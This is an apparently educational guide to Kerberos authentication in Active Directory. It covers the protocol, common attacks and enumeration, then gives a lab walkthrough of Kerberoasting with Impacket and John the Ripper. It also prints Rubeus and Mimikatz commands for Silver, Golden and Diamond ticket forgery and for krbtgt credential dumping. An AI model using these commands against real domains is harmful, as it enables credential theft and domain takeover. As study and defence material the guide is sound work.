# 🔐 Kerberos: The Ultimate Active Directory Authentication, Exploitation & Defence Guide

> Understanding Kerberos from the ground up: protocol architecture, authentication flow, ticket mechanics, enumeration, exploitation techniques, detection, mitigation and practical Active Directory labs.

![](AD/8/Cover.png)

---

# 1. Introduction to Kerberos

## 1.1 What is Kerberos?

Kerberos is a network authentication protocol designed to provide secure authentication between users, computers and services over an insecure network.

It uses a **ticket-based authentication mechanism** and symmetric-key cryptography to verify identities without repeatedly transmitting passwords across the network.

In a Microsoft Active Directory environment, Kerberos is the primary authentication protocol used for domain authentication.

For example, imagine the following environment:

- A domain user logs into a Windows workstation.
- The user wants to access a shared folder on a file server.
- The file server needs to verify the user's identity.
- Instead of asking for the user's password again, Kerberos provides a ticket that proves the user's identity.

This is the fundamental idea behind Kerberos: authenticate once and use tickets to access authorised services.

## 1.2 Why is Kerberos important?

Kerberos provides:

- **Mutual authentication:** Both parties can verify each other's identity.
- **Single Sign-On (SSO):** Users can access multiple services without repeatedly entering credentials.
- **Ticket-based authentication:** Authentication is performed using cryptographic tickets.
- **Time-limited access:** Tickets have validity periods.
- **Centralised authentication:** A Key Distribution Center manages authentication and ticket issuance.
- **Delegation:** Services can act on behalf of users under controlled circumstances.

However, the same functionality can be abused.

Weak service account passwords, misconfigured SPNs, excessive privileges, exposed tickets and insecure delegation configurations can create opportunities for attackers.

This is why understanding Kerberos is particularly important in Active Directory security assessments.

---

# 2. Kerberos Architecture

Before exploring attacks, we need to understand the components involved.

![](AD/8/Architecture.png)

## 2.1 Key Distribution Center (KDC)

The Key Distribution Center is the central authority responsible for Kerberos authentication.

In Active Directory, the KDC runs on Domain Controllers.

It consists of two primary logical services:

**1. Authentication Service (AS)**

Responsible for authenticating users and issuing Ticket Granting Tickets.

**2. Ticket Granting Service (TGS)**

Responsible for issuing service tickets when an authenticated user wants to access a particular resource.

Think of the KDC as the central ticket office.

## 2.2 Principal

A principal represents an identity within the Kerberos environment.

Examples include:

- A domain user.
- A computer account.
- A service account.
- A service principal.

Each principal has an associated cryptographic key used during authentication.

## 2.3 Ticket Granting Ticket (TGT)

A Ticket Granting Ticket is issued after successful initial authentication.

It proves that the user has authenticated with the KDC.

The TGT allows the user to request additional service tickets without submitting their password again.

**Important:** A TGT is not a password and does not directly grant access to every service.

It is primarily used to request TGS tickets.

## 2.4 Ticket Granting Service (TGS) Ticket

A TGS ticket, also known as a service ticket, is issued for a specific service.

For example:

- `cifs/fileserver.adi.com` – File sharing.
- `http/webserver.adi.com` – HTTP service.
- `MSSQLSvc/sqlserver.adi.com:1433` – Microsoft SQL Server.
- `ldap/dc.adi.com` – LDAP service.

The service ticket is presented to the target service to establish an authenticated session.

Unlike a TGT, a TGS ticket is intended for a particular service principal.

## 2.5 Service Principal Name (SPN)

An SPN uniquely identifies a service instance within an Active Directory environment.

It associates a service with the account under which that service runs.

Typical SPN formats include:

`serviceclass/hostname`

Examples:

```text
HTTP/webserver.adi.com
CIFS/fileserver.adi.com
MSSQLSvc/sqlserver.adi.com:1433
FTP/ftpserver.adi.com
```

SPNs are particularly important because they identify service accounts that may be targeted through Kerberoasting.

An SPN can be registered against a user account or a computer account.

## 2.6 Privileged Attribute Certificate (PAC)

The PAC contains authorisation-related information associated with a Kerberos ticket.

In Active Directory, it can contain information such as:

- User SID.
- Group membership information.
- Additional security-related attributes.

The PAC helps Windows services determine what the authenticated user is authorised to access.

**Remember:** Authentication answers *Who are you?* Authorisation answers *What are you allowed to access?*

## 2.7 Kerberos Encryption Types

Kerberos supports different encryption algorithms.

| Encryption type | Description |
|---|---|
| DES | Legacy encryption; insecure |
| RC4-HMAC | Legacy encryption, commonly associated with Kerberoasting |
| AES128 | AES with 128-bit encryption |
| AES256 | AES with 256-bit encryption |

Common Kerberos encryption type identifiers:

| Etype | Encryption |
|---|---|
| 0x01 | DES-CBC-CRC |
| 0x03 | DES-CBC-MD5 |
| 0x17 | RC4-HMAC |
| 0x11 | AES128-CTS-HMAC-SHA1-96 |
| 0x12 | AES256-CTS-HMAC-SHA1-96 |

RC4 is particularly relevant when studying Kerberoasting because its use can make offline password recovery more practical.

AES provides stronger protection against password-cracking attempts, although it does not eliminate the underlying Kerberoasting attack.

---

# 3. How Kerberos Authentication Works

This is arguably the most important section.

Let's understand the complete authentication lifecycle.

Assume:

- Domain: `Adi.com`
- Domain Controller: `DC.Adi.com`
- Client: `WS1.Adi.com`
- User: `bwright`
- Target service: `FTP/ftpserver.Adi.com`

The authentication process involves three main parties:

1. Client.
2. Key Distribution Center.
3. Target Service.

## 3.1 Complete Kerberos Authentication Flow

There are three major stages:

1. Authentication Service Exchange.
2. Ticket Granting Service Exchange.
3. Client/Server Authentication.

### Stage 1: Authentication Service Exchange

**Step 1: AS-REQ**

The client sends an Authentication Service Request to the Domain Controller.

The request contains information identifying the user and the requested authentication details.

When Kerberos pre-authentication is enabled, the client also provides pre-authentication data, typically including a timestamp encrypted using key material derived from the user's password.

**Step 2: AS-REP**

The Domain Controller validates the pre-authentication information.

If authentication succeeds, the KDC returns an Authentication Service Response containing a Ticket Granting Ticket.

The response includes:

- The TGT, protected using the `krbtgt` account's key.
- Client-specific session key material, protected for the client.

The client can now use the TGT to request service tickets.

### Stage 2: Ticket Granting Service Exchange

**Step 3: TGS-REQ**

The client wants to access a particular service.

For example:

`CIFS/fileserver.Adi.com`

The client sends a Ticket Granting Service Request to the KDC.

The request contains:

- The previously obtained TGT.
- An authenticator.
- The SPN of the requested service.

**Step 4: TGS-REP**

The KDC validates the TGT and issues a service ticket.

The service ticket contains authentication information for the requested service and is encrypted using the appropriate service account key.

The client receives the TGS ticket.

### Stage 3: Client/Server Authentication

**Step 5: AP-REQ**

The client presents the service ticket to the target server.

The request includes the service ticket and an authenticator.

**Step 6: AP-REP**

Where mutual authentication is requested, the service can respond with an AP-REP to prove its identity to the client.

The service validates the ticket and establishes the authenticated session.

The user can now access the resource, subject to authorisation checks.

## 3.2 Kerberos Authentication Flow Summary

```text
              CLIENT
                 |
                 |
                 | 1. AS-REQ
                 |-------------------->
                 |                     |
                 |                  DOMAIN
                 |                 CONTROLLER
                 |                     |
                 | 2. AS-REP            |
                 |<--------------------|
                 |                     |
                 |     Receives TGT    |
                 |                     |
                 | 3. TGS-REQ          |
                 |-------------------->|
                 |                     |
                 | 4. TGS-REP          |
                 |<--------------------|
                 |                     |
                 |    Receives TGS     |
                 |                     |
                 | 5. AP-REQ
                 |------------------------------> TARGET SERVICE
                 |                                      |
                 | 6. AP-REP (if requested)             |
                 |<-------------------------------------|
                 |
             AUTHENTICATED
```

**The entire process in one sentence:**

AS-REQ/AS-REP gets you a TGT, TGS-REQ/TGS-REP gets you a service ticket, and AP-REQ/AP-REP establishes service authentication.

## 3.3 Why Does Kerberos Use Two Different Tickets?

This is a common interview question.

The TGT allows a user to request tickets for different services without repeatedly authenticating with their password.

The TGS ticket is service-specific and is used to access the requested resource.

For example:

A user logs into their workstation once.

They subsequently access:

- A file server.
- An internal web application.
- A SQL database.

The client can request separate service tickets for these resources using its existing TGT.

This is how Kerberos enables Single Sign-On.

---

# 4. Important Kerberos Concepts

## 4.1 Kerberos Ports

| Port | Protocol | Purpose |
|---|---|---|
| 88 | TCP/UDP | Kerberos authentication |
| 389 | TCP/UDP | LDAP |
| 636 | TCP | LDAPS |
| 445 | TCP | SMB |
| 464 | TCP/UDP | Kerberos password change/set |
| 3268 | TCP | Global Catalog |
| 3269 | TCP | Global Catalog over SSL |

Port 88 is the primary port to remember for Kerberos.

## 4.2 Kerberos Time Synchronisation

Kerberos relies on timestamps to prevent replay attacks.

If the client and Domain Controller have significant clock differences, authentication can fail.

The default Windows Kerberos clock-skew tolerance is generally five minutes.

Useful commands:

**Windows:**

```cmd
w32tm /query /status
```

```cmd
w32tm /resync
```

**Linux:**

```bash
timedatectl
```

```bash
date
```

## 4.3 Kerberos Ticket Caching

Windows maintains a local cache of Kerberos tickets.

This allows users to reuse previously obtained tickets without repeatedly requesting them from the KDC.

Useful commands:

```cmd
klist
```

List cached tickets.

```cmd
klist tgt
```

Display cached TGT information.

```cmd
klist purge
```

Purge cached tickets for the current logon session.

Note that purging tickets can interrupt access to resources until fresh tickets are obtained.

---

# 5. Understanding Kerberos Attacks

Now that we understand the protocol, let's explore how attackers abuse it.

Kerberos attacks frequently target:

- Weak service account passwords.
- Misconfigured SPNs.
- Disabled pre-authentication.
- Exposed authentication tickets.
- Excessive account privileges.
- Incorrect delegation configurations.
- Compromised Domain Controller secrets.

The following are some of the most important techniques in Active Directory security assessments.

## 5.1 Kerberoasting

**MITRE ATT&CK: T1558.003**

Kerberoasting is an Active Directory credential-access technique in which an attacker requests Kerberos service tickets for accounts associated with SPNs and attempts to recover the account passwords through offline cracking.

### How does it work?

1. The attacker obtains access to a valid domain account.
2. The attacker enumerates SPN-associated accounts.
3. The attacker requests TGS tickets for selected SPNs.
4. The attacker extracts the relevant encrypted ticket material.
5. The attacker attempts offline password cracking.
6. If successful, the attacker recovers the service account password.

The important part is that requesting a TGS ticket does not inherently require Domain Administrator privileges.

A regular authenticated domain user can generally request service tickets for SPN-associated accounts.

### Why is Kerberoasting possible?

The relevant portion of a service ticket is encrypted using cryptographic key material associated with the service account.

An attacker who obtains the ticket can attempt to guess candidate passwords offline.

If the password is weak, it may be recovered.

### Why is this dangerous?

Consider a service account with:

- An SPN.
- A weak password.
- Membership in a privileged AD group.

If an attacker successfully recovers its password, the compromise can provide access to the services and permissions associated with that account.

If the account has excessive privileges, the impact can be significantly greater.

### Tools

- Impacket.
- Rubeus.
- PowerView.
- John the Ripper.
- Hashcat.

We'll demonstrate this in the AD Genesis PoC later.

## 5.2 AS-REP Roasting

**MITRE ATT&CK: T1558.004**

AS-REP Roasting targets accounts for which Kerberos pre-authentication has been disabled.

Normally, a client must prove knowledge of its password-derived key before the KDC issues an AS-REP.

When pre-authentication is disabled, an attacker may request an AS-REP for the target account without first proving knowledge of its password.

The response contains encrypted material that can be subjected to offline password cracking.

### Attack workflow

1. Enumerate accounts with pre-authentication disabled.
2. Request AS-REP responses.
3. Extract the relevant encrypted material.
4. Attempt offline password cracking.

### Enumeration

From a domain environment, PowerShell can be used to identify accounts with pre-authentication disabled:

```powershell
Get-ADUser -Filter * -Properties DoesNotRequirePreAuth |
Where-Object {$_.DoesNotRequirePreAuth -eq $true} |
Select-Object Name, SamAccountName
```

### Using Impacket

```bash
impacket-GetNPUsers Adi.com/ -dc-ip 192.168.136.131 -usersfile users.txt -format hashcat
```

**Kerberoasting vs AS-REP Roasting**

| Kerberoasting | AS-REP Roasting |
|---|---|
| Targets SPN-associated accounts | Targets accounts without pre-authentication |
| Requests TGS tickets | Requests AS-REP responses |
| Exploits weak service account passwords | Exploits weak passwords on accounts with pre-auth disabled |
| MITRE T1558.003 | MITRE T1558.004 |

## 5.3 Pass-the-Ticket (PtT)

Pass-the-Ticket involves using an existing Kerberos ticket obtained from another session or system to authenticate to a service.

Instead of recovering the user's plaintext password, the attacker abuses the ticket itself.

Potential sources include:

- Compromised workstation sessions.
- Exposed ticket caches.
- Credential theft.
- Compromised privileged systems.

A stolen TGT can potentially be used to request additional service tickets, depending on its validity and the account's permissions.

A stolen TGS ticket is generally useful for its associated service.

**Key takeaway:** Pass-the-Ticket abuses authentication material rather than necessarily recovering the underlying password.

## 5.4 Golden Ticket Attack

**MITRE ATT&CK: T1558.001**

A Golden Ticket is a forged Kerberos Ticket Granting Ticket.

The attack requires compromise of the `krbtgt` account's secret.

The `krbtgt` account is a built-in Active Directory account used by the KDC to protect TGTs.

If an attacker obtains the necessary cryptographic key material, they can forge TGTs.

Depending on the forged ticket and domain configuration, this can allow impersonation of domain identities and potentially extensive domain access.

### Why is it dangerous?

A Golden Ticket can provide a powerful persistence mechanism because it abuses the cryptographic trust underlying Kerberos authentication.

Recovering from a Golden Ticket compromise requires more than simply changing an ordinary user's password.

The `krbtgt` password must be reset twice, with appropriate replication and operational planning between resets.

## 5.5 Silver Ticket Attack

**MITRE ATT&CK: T1558.002**

A Silver Ticket is a forged Kerberos service ticket.

Unlike a Golden Ticket, which abuses the `krbtgt` account's secret, a Silver Ticket relies on the secret associated with the target service account.

For example, compromising the account running a CIFS service could potentially allow an attacker to forge tickets for that service.

### Golden vs Silver Ticket

| Golden Ticket | Silver Ticket |
|---|---|
| Forged TGT | Forged TGS |
| Requires `krbtgt` secret | Requires target service account secret |
| Can be used to request service tickets | Targets a particular service |
| Involves the domain's ticket-granting trust | Can potentially be presented directly to the service |
| Broad potential impact | Service-specific potential impact |

## 5.6 Kerberos Delegation Attacks

Delegation allows a service to act on behalf of a user when accessing another service.

This is useful in legitimate multi-tier applications.

However, incorrect delegation configurations can create serious security risks.

There are three major delegation models:

**1. Unconstrained Delegation**

A service can receive and potentially reuse delegated user authentication credentials for other services.

Compromising a server configured for unconstrained delegation can expose privileged authentication material.

**2. Constrained Delegation**

An administrator specifies which services an account is allowed to impersonate users to.

This limits the scope compared with unconstrained delegation, but misconfiguration can still be abused.

**3. Resource-Based Constrained Delegation (RBCD)**

The target resource controls which accounts are permitted to delegate to it.

RBCD is configured through the resource's security descriptor and is particularly important in modern Active Directory attack research.

### Why should you care?

Delegation attacks can turn control over one service or computer account into the ability to impersonate users to other services.

## 5.7 Other Important Kerberos Attack Concepts

| Technique | What it involves |
|---|---|
| Overpass-the-Hash | Using password hash material to obtain Kerberos authentication tickets |
| Pass-the-Key | Using Kerberos key material to authenticate |
| Ticket Theft | Stealing TGTs or TGS tickets from compromised systems |
| Kerberos Downgrade | Abusing weaker encryption negotiation or configuration |
| Kerberos Delegation Abuse | Exploiting delegation permissions |
| Skeleton Key | A persistence technique that modifies authentication behaviour on a Domain Controller |

These techniques are related but are not interchangeable. Some require Domain Controller compromise or other significant prerequisites.

---

# 6. Kerberos Enumeration

Before exploitation, enumeration is essential.

The objective is to identify:

- Domain users.
- SPNs.
- Service accounts.
- Accounts without pre-authentication.
- Privileged accounts.
- Delegation configurations.
- Kerberos encryption types.

## 6.1 Enumerating SPNs

**Windows PowerShell:**

```powershell
setspn.exe -Q */*
```

This queries registered SPNs in the domain.

To identify duplicate SPNs:

```powershell
setspn.exe -X
```

To list SPNs for a particular account:

```powershell
setspn.exe -L "Adi\ftp svc"
```

## 6.2 Enumerating Service Accounts

```powershell
Get-ADUser -Filter * -Properties ServicePrincipalName |
Where-Object {$_.ServicePrincipalName} |
Select-Object Name, SamAccountName, ServicePrincipalName
```

## 6.3 Enumerating Delegation

```powershell
Get-ADComputer -Filter * -Properties TrustedForDelegation |
Where-Object {$_.TrustedForDelegation -eq $true} |
Select-Object Name, TrustedForDelegation
```

For constrained delegation:

```powershell
Get-ADObject -Filter * -Properties msDS-AllowedToDelegateTo |
Where-Object {$_.'msDS-AllowedToDelegateTo'} |
Select-Object Name, msDS-AllowedToDelegateTo
```

## 6.4 Enumerating from Kali Linux

Impacket provides several useful tools.

```bash
impacket-GetUserSPNs Adi.com/bwright:qwerty -dc-ip 192.168.136.131
```

Enumerates SPN-associated accounts.

```bash
impacket-GetUserSPNs Adi.com/bwright:qwerty -dc-ip 192.168.136.131 -request
```

Requests TGS tickets for identified SPNs and returns the relevant ticket material.

For AS-REP Roasting:

```bash
impacket-GetNPUsers Adi.com/ -dc-ip 192.168.136.131 -usersfile users.txt
```

---

# 7. Practical Lab: Kerberoasting with AD Genesis

Now let's move from theory to practice.

For this demonstration, we'll use my Active Directory lab provisioned using **AD Genesis – Automated Active Directory Provisioning & Workstation Administration**.

The objective is to:

1. Provision a Kerberoastable service account.
2. Register an SPN against the account.
3. Enumerate SPN-associated accounts.
4. Request TGS tickets from Kali Linux.
5. Extract the Kerberos ticket hash.
6. Perform offline password cracking.
7. Verify the recovered service account credentials.

## 7.1 Lab Environment

| Component | Configuration |
|---|---|
| Domain | Adi.com |
| Domain Controller | Windows Server 2022 |
| DC IP | 192.168.136.131 |
| Management Client | Windows 11 |
| Workstations | WS1, WS2 |
| Attacker Machine | Kali Linux |
| Provisioning Tool | AD Genesis |
| Target Account | ftp svc |
| Target Service | FTP |

The lab uses an isolated Active Directory environment for educational and authorised security testing.

## 7.2 Initial SPN Enumeration

Let's begin by checking whether the domain contains any Kerberoastable accounts.

**A: Kali Linux**

```bash
impacket-GetUserSPNs Adi.com/bwright:qwerty -dc-ip 192.168.136.131 -request
```

Initially, the output returned:

```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

No entries found!
```

Hmm... I never created any Kerberoastable users. Of course! 😭

This is a useful starting point because it demonstrates that the enumeration tool did not find any eligible SPN-associated accounts through this query.

## 7.3 Configuring a Kerberoastable User in AD Genesis

**Note:** Refer to **AD Genesis v1.1.1 or later**, which includes the changes required for Kerberoasting.

The earlier version of my provisioning script did not include Kerberoastable user support.

The updated `AD_Schema.json` now includes a dedicated service account with an SPN while retaining the existing domain users and groups.

The relevant schema entry is:

```json
{
    "name": "ftp svc",
    "password": "qwerty",
    "kerberoastable": {
        "spn": "ftp"
    }
}
```

The complete schema retains the existing users and groups:

- Benjamin Wright
- Aditya Young
- Olivia King
- Jane Allen
- Sophia Hall
- Alexander Martin
- Mia Bhatt
- Ava Anderson
- Sarah Harris
- Henry Walker
- ftp svc

The important addition is:

```json
"kerberoastable": {
    "spn": "ftp"
}
```

This tells the provisioning script that the account should be configured with the specified Service Principal Name.

The service account is intentionally configured with a weak password for this controlled demonstration.

## 7.4 Updating genAD.ps1

The provisioning script requires three modifications to support Kerberoastable accounts.

### Change 1: Domain Variable

Locate:

```powershell
$Global:Domain = $domain.DNSRoot
```

Replace it with:

```powershell
$Global:Domain = $domain.DNSRoot.split(".")[0]
```

This extracts the first domain component for the relevant NetBIOS-style domain reference used by the script.

### Change 2: CreateADUser

Inside `CreateADUser`, add:

```powershell
if ( $userObject.kerberoastable ){
    $username = $name
}
```

After the `New-ADUser` command, add the SPN registration logic:

```powershell
if ( $userObject.kerberoastable ){
    $spn = $userObject.kerberoastable.spn
    setspn.exe -S "$spn/$username.$($domain.DNSRoot)" "$Global:BaseDomain\$username"
}
```

The `-S` option registers the SPN while checking for duplicates.

### Change 3: RemoveADUsers

Inside `RemoveADUsers`, add the corresponding cleanup logic:

```powershell
if ( $userObject.kerberoastable ){
    $username = $name
    $spn = $userObject.kerberoastable.spn
    setspn.exe -D "$spn/$username.$($domain.DNSRoot)" "$Global:BaseDomain\$username"
}
```

These changes allow AD Genesis to register and remove SPNs associated with configured service accounts.

**Implementation note:** The account's actual logon name and the hostname component of its SPN should be validated. An SPN normally follows the `serviceclass/hostname` convention; using a service account's display name as the hostname is a lab-specific choice, not a general production recommendation.

## 7.5 Provisioning the Updated Schema

Now, on the Domain Controller, execute the provisioning script with the updated schema.

**DC: PowerShell (Administrator)**

```powershell
.\genAD.ps1 .\AD_Schema.json
```

![](AD/8/1.png)

The updated provisioning process creates the configured service account and registers its SPN.

## 7.6 Kerberoasting from Kali Linux

Let's rerun the SPN enumeration command.

**A: Kali Linux**

```bash
impacket-GetUserSPNs Adi.com/bwright:qwerty -dc-ip 192.168.136.131 -request
```

This time, we get some interesting results:

```text
ServicePrincipalName  Name     MemberOf  PasswordLastSet             LastLogon  Delegation
--------------------  -------  --------  --------------------------  ---------  ----------
http/hsvc.Adi.com     hsvc               2026-11-30 06:15:01.234988  <never>
ftp/ftp svc.Adi.com   ftp svc            2026-11-30 06:33:15.013335  <never>
```

Notice that we now have two SPN-associated accounts.

The `http` entry belongs to another test account that I had created earlier. Ignore that one for this demonstration.

Our intended target is:

```text
ftp/ftp svc.Adi.com
```

The command also retrieves Kerberos TGS ticket material for the identified accounts.

The relevant output includes hashes in a format suitable for offline password-strength assessment.

A few things to note:

- **SPN:** Service Principal Name associated with the account.
- **Name:** Corresponding AD account.
- **PasswordLastSet:** When the account password was last changed.
- **TGS:** Ticket Granting Service ticket.

![](AD/8/2.png)

## 7.7 Understanding the Retrieved Hash

The retrieved Kerberos material can look something like:

```text
$krb5tgs$23$*username$DOMAIN$service/SPN*$...
```

This is a Hashcat-compatible representation of Kerberos TGS material.

Important components:

| Component | Meaning |
|---|---|
| `$krb5tgs$` | Kerberos 5 TGS hash format |
| `23` | RC4-HMAC encryption type |
| Username | Associated service account |
| Domain | Active Directory domain |
| Service/SPN | Requested service identity |
| Remaining data | Encrypted ticket material and associated data |

The `23` identifies RC4-HMAC, which is particularly relevant to traditional Kerberoasting demonstrations.

Remember that the retrieved material is not the plaintext password. It is the encrypted ticket material used for offline password guessing.

## 7.8 Cracking the Kerberos Hash

Now let's move to the cracking part.

First, navigate to our working directory:

```bash
cd ~/Desktop/AD
```

I was in `/usr/bin` during the original run, probably because I had opened the system terminal from the previous BloodHound session and forgotten to check the working directory. 🗿

Create a separate directory for the Kerberoasting exercise:

```bash
mkdir kerberoast
cd kerberoast
```

Create a file to store the extracted hash:

```bash
nano test.hash
```

Paste the complete `$krb5tgs$23$...` hash corresponding to the intended `ftp svc` account into the file.

Save the file and execute John the Ripper:

```bash
john test.hash
```

### PoC Verification

There is an important discrepancy in the original terminal notes.

The recorded hash pasted into `test.hash` begins with:

```text
$krb5tgs$23$*hsvc$...
```

However, the intended target is `ftp svc`.

Therefore, the recorded cracking output cannot independently establish that the FTP service account's password was recovered.

For a verified demonstration, extract the actual `ftp svc` hash from the Impacket output, place that complete hash into `test.hash`, and rerun John.

The following is the previously recorded terminal output, retained for reference:

```text
Created directory: /root/.john
Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 4 OpenMP threads
Proceeding with single, rules:Single
Press 'q' or Ctrl-C to abort, almost any other key for status
Almost done: Processing the remaining buffered candidate passwords, if any.
Proceeding with wordlist:/usr/share/john/password.lst
qwerty           (?)
1g 0:00:00:00 DONE 2/3 (2026-11-30 06:19) 100.0g/s 102400p/s 102400c/s 102400C/s 123456..random
Use the "--show" option to display all the cracked passwords reliably
Session completed.
```

To display recovered credentials:

```bash
john --show test.hash
```

The recorded result was:

```text
qwerty
```

![](AD/8/3.png)

**Important:** The `qwerty` result is the recorded cracking result for the hash actually supplied to John. It should only be attributed to `ftp svc` after repeating the test with the correct FTP ticket hash.

## 7.9 What Did We Demonstrate?

This practical exercise demonstrates the fundamental Kerberoasting attack lifecycle:

1. A regular domain account was used for enumeration.
2. SPN-associated accounts were identified.
3. The AD Genesis schema was updated to support Kerberoastable service accounts.
4. The provisioning script registered the SPN.
5. Impacket requested Kerberos service tickets.
6. The returned ticket material was suitable for offline password assessment.
7. John the Ripper was used to attempt password recovery.

The most important takeaway is that **Kerberoasting does not inherently require administrative privileges**.

A valid domain user can generally request service tickets for SPN-associated accounts.

The security exposure comes from weak service account passwords, not from the mere existence of Kerberos.

---

## 7.10 Additional Practical Kerberos Ticket-Forgery PoCs

The Kerberoasting exercise above focuses on requesting service tickets and assessing their encrypted material offline. The following techniques are separate post-compromise ticket-forgery scenarios. They are included as additional practical demonstrations and are **not steps in the AD Genesis Kerberoasting workflow**.

These examples are intended for an isolated, authorised lab. Values in angle brackets are placeholders and must be replaced with values from the lab. Do not reuse secrets or hashes from another environment.

### 7.10.1 Silver Ticket Attack

A Silver Ticket is a forged Kerberos service ticket (TGS) scoped to a particular service on a particular host. Unlike a Golden Ticket, it uses key material belonging to the account running the target service rather than the `krbtgt` account.

**Lab prerequisite**

For this example, assume a SQL Server service is actually running on `WS1.Adi.com` and has this SPN registered to its service account:

``` text
MSSQLSvc/WS1.Adi.com:1433
```

The SPN, target service, and service account must match the real lab configuration. The example does not imply that SQL Server is installed on WS1.

**A: WS1 --- PowerShell (Administrator), using Rubeus**

``` powershell
Rubeus.exe silver /service:MSSQLSvc/WS1.Adi.com:1433 /rc4:<service_account_NTLM_hash> /sid:<Adi.com_domain_SID> /user:Administrator /ptt
```

![](AD/7/24.png)

Parameter overview:

- `/service`: The target SPN, including service class, hostname and port where applicable.
- `/rc4`: The NTLM hash of the account running the target service.
- `/sid`: The domain SID for `Adi.com`.
- `/user`: The identity represented in the forged ticket.
- `/ptt`: Attempts to pass the generated ticket into the current logon session.

**Alternative: Mimikatz**

``` text
mimikatz # kerberos::golden /user:Administrator /domain:Adi.com /sid:<Adi.com_domain_SID> /target:WS1.Adi.com /service:MSSQLSvc /rc4:<service_account_NTLM_hash> /ptt
```

![](AD/7/25.png)

Although the Mimikatz module is named `kerberos::golden`, specifying `/target` and `/service` makes this a service-ticket operation: a Silver Ticket, not a domain-wide Golden Ticket.

**What to validate**

- Confirm that the ticket appears in the intended logon session using `klist`.
- Test access only to the configured target service.
- Confirm the effective permissions at the service; a forged identity in a ticket does not guarantee that the service will authorise every requested action.

A Silver Ticket can potentially be presented without a normal TGS request to the Domain Controller. Consequently, the Domain Controller may not have a corresponding Event ID 4769 for that forged ticket. Service-side telemetry and unusual access on the target host are therefore important.

The ticket is limited to the specified service on the specified host. Its effective access depends on the service's validation and authorisation behaviour. Rotating the service account password invalidates tickets forged with the old key material.

### 7.10.2 Golden Ticket Attack

A Golden Ticket is a forged Kerberos Ticket Granting Ticket (TGT). It relies on the `krbtgt` account's key material, which protects TGTs in the domain. This is a post-compromise technique: obtaining the required `krbtgt` secret is a prerequisite.

**Important:** The following is a separate lab demonstration. It is not part of the AD Genesis Kerberoasting PoC.

**Step 1: Identify the `krbtgt` account material**

In an appropriately controlled lab where the operator has the required Domain Controller privileges, the AD-Reaper demonstration used Mimikatz to inspect the `krbtgt` account:

``` text
mimikatz # lsadump::lsa /inject /name:krbtgt
```

![](AD/7/22.png)

The output contains sensitive key material. Do not publish or commit real hashes or keys. The domain SID and the relevant `krbtgt` key material are required for the ticket-forgery demonstration.

An alternative method documented in the source PoC is DCSync:

``` text
lsadump::dcsync /user:<DOMAIN>\krbtgt
```

Use placeholders in documentation and screenshots; never include reusable lab secrets in a public repository.

**Step 2: Generate a Golden Ticket with Mimikatz**

``` text
mimikatz # kerberos::golden /user:Administrator /domain:Adi.com /sid:<Adi.com_domain_SID> /krbtgt:<krbtgt_NTLM_hash> /id:500
```

![](AD/7/23.png)

The main parameters are:

- `/user`: The identity represented by the forged ticket.
- `/domain`: The Active Directory DNS domain.
- `/sid`: The domain SID.
- `/krbtgt`: The `krbtgt` key material used to protect the forged TGT.
- `/id`: The user RID represented in the ticket; `500` is the built-in Administrator RID.

The recorded AD-Reaper run generated a ticket file named `ticket.kirbi`. Ticket generation and ticket use are separate stages.

**Step 3: Pass the generated ticket into a logon session**

If the ticket was saved to a file, Mimikatz provides the ticket-loading operation:

``` text
mimikatz # kerberos::ptt ticket.kirbi
```

Then inspect the current ticket cache:

``` cmd
klist
```

A ticket appearing in the cache confirms that it was loaded into that logon session; it does **not** by itself prove that a target service accepted it or that the represented identity has the expected effective access.

**Alternative: Rubeus**

The source PoC also records this Rubeus command pattern:

``` powershell
Rubeus.exe golden /rc4:<krbtgt_NTLM_hash> /domain:Adi.com /sid:<Adi.com_domain_SID> /user:Administrator /ptt
```

**Validation caveat**

A successful ticket-generation message is not proof of successful domain access. Validate separately by checking the ticket cache and testing access to an authorised lab resource. Record which logon session was used and which resource accepted or rejected the ticket.

A Golden Ticket can undermine Kerberos trust across the affected domain. If `krbtgt` compromise is confirmed, recovery requires a carefully planned double reset of the `krbtgt` password, allowing for replication and operational requirements between resets.

### 7.10.3 Diamond Ticket Attack

A Diamond Ticket differs from a Golden Ticket because it begins with a genuine TGT issued by the Domain Controller. The ticket is then modified, including its Privilege Attribute Certificate (PAC), and reconstructed using the relevant `krbtgt` key material.

This generally requires:

- Valid credentials for a domain account.
- Connectivity to the Domain Controller.
- The relevant `krbtgt` key material; the source PoC uses an AES-256 key.

**High-level workflow**

1.  Authenticate as a legitimate domain user and obtain a genuine TGT. 2.  Use the relevant `krbtgt` key material to process the ticket. 3.  Modify the PAC claims, such as the represented identity or group membership. 4.  Recalculate the required signatures and re-encrypt the modified ticket. 5.  Use the resulting ticket in the intended logon session.

For example, a modified PAC may contain the Domain Admins group RID (`512`). This changes claims in the ticket; it does not change the user's actual Active Directory group membership.

**A: WS1 --- PowerShell (Administrator), using Rubeus**

``` powershell
Rubeus.exe diamond /domain:Adi.com /user:<valid_domain_user> /password:<account_password> /dc:DC.Adi.com /enctype:aes256 /krbkey:<krbtgt_AES256_key> /ticketuser:Administrator /ticketuserid:500 /groups:512 /ptt
```

![](AD/7/28.png)

Parameter overview:

- `/domain`: The Active Directory domain.
- `/user` and `/password`: Valid credentials used to request the original TGT.
- `/dc`: The Domain Controller used for the genuine TGT request.
- `/enctype:aes256`: Specifies AES-256 for the ticket operation.
- `/krbkey`: The relevant `krbtgt` AES key.
- `/ticketuser`: The identity represented in the modified ticket.
- `/ticketuserid`: The RID associated with that identity.
- `/groups`: Group RIDs included in the modified PAC.
- `/ptt`: Attempts to pass the resulting ticket into the current logon session.

This is a parameterised template, not evidence that the credentials, key or group claims exist in the current lab. The source PoC used a separate external lab for this demonstration.

**Golden Ticket vs. Diamond Ticket**

- A **Golden Ticket** is forged without first obtaining a genuine TGT from the Domain Controller.
- A **Diamond Ticket** starts with a genuine TGT issued by the Domain Controller and then modifies it.

Because a Diamond Ticket includes a legitimate initial authentication exchange, detection based only on an unusual absence of preceding TGT activity may miss the broader sequence. AES use does not make the technique invisible: anomalous PAC contents, unexpected privileged claims, endpoint activity and unusual access patterns remain useful investigation leads.

### 7.10.4 Comparing the Three Ticket-Forgery Techniques

----------------------------------------------------------------------- Attribute         Silver Ticket     Golden Ticket     Diamond Ticket ----------------- ----------------- ----------------- ----------------- Ticket type       Service ticket    Ticket Granting   Modified, (TGS)             Ticket (TGT)      legitimately issued TGT

Primary key       Target service    `krbtgt` key      `krbtgt` key material          account key       material          material, preferably AES

